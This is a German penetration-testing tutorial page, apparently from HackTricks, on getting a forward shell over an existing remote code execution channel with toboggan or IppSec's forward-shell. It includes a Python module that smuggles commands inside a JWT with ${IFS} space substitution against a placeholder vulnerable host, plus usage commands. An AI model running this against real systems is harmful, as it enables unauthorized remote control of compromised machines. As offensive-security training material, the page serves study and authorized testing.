# <span class="translation-source-anchor" id="forward-shells-over-an-existing-rce-channel"></span>Forward-Shells über einen bestehenden RCE-Kanal

{{#include ../banners/hacktricks-training.md}}


Wenn RCE verfügbar ist, eine Reverse-Shell jedoch durch eine Firewall, NAT oder ausgehende Filterung blockiert wird, kann eine Forward-Shell über den RCE-Kanal eine halbinteraktive Sitzung ermöglichen.<sup>[[1]](#references)</sup>

Ein empfohlenes Tool für diesen Zweck ist [toboggan](https://github.com/n3rada/toboggan.git), das ein Primitive zur Befehlsausführung in eine interaktive Sitzung einbindet.<sup>[[1]](#references)</sup>

Um toboggan zu verwenden, erstellen Sie ein Python-Modul, das auf den RCE-Kontext Ihres Zielsystems zugeschnitten ist. Die Modulschnittstelle erwartet eine Funktion `execute(command, timeout)`, die die Befehlsausgabe zurückgibt.<sup>[[1]](#references)</sup> Ein Modul namens `nix.py` könnte beispielsweise folgendermaßen aufgebaut sein:

```python3
import jwt
import httpx

def execute(command: str, timeout: float = None) -> str:
    # Generate JWT Token embedding the command, using space-to-${IFS} substitution for command execution
    token = jwt.encode(
        {"cmd": command.replace(" ", "${IFS}")}, "!rLsQaHs#*&L7%F24zEUnWZ8AeMu7^", algorithm="HS256"
    )

    response = httpx.get(
        url="https://vulnerable.io:3200",
        headers={"Authorization": f"Bearer {token}"},
        timeout=timeout,
        # ||BURP||
        verify=False,
    )

    # Check if the request was successful
    response.raise_for_status()

    return response.text
```

Führen Sie das Modul mit der aktuellen Befehlszeilenform von toboggan aus:<sup>[[1]](#references)</sup>

```shell
toboggan nix.py
```

Dadurch wird die interaktive Sitzung gestartet. Für das integrierte Burp-Suite-Backend verwenden Sie `toboggan --request burp_request.xml`; für ein Command-Wrapper-Backend verwenden Sie `toboggan --exec-wrapper '<command_template>'`.<sup>[[1]](#references)</sup>

Eine weitere Möglichkeit ist die Forward-Shell-Implementierung von `IppSec`: [**https://github.com/IppSec/forward-shell**](https://github.com/IppSec/forward-shell).<sup>[[2]](#references)</sup>

Sie müssen die folgenden Teile ändern:<sup>[[2]](#references)</sup>

- Die URL des anfälligen Hosts
- Das Präfix und Suffix Ihrer Payload (falls vorhanden)
- Die Art, wie die Payload gesendet wird (Header? Daten? zusätzliche Informationen?)

Anschließend können Sie **Befehle senden** oder den Befehl **`upgrade`** verwenden, um eine vollständige PTY zu erhalten. Die Implementierung fragt die Ausgabe in einem ungefähren Intervall von 1,3 Sekunden ab.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Rodelschlitten](https://github.com/n3rada/toboggan)
- [2] [Forward-Shell](https://github.com/IppSec/forward-shell)

{{#include ../banners/hacktricks-training.md}}
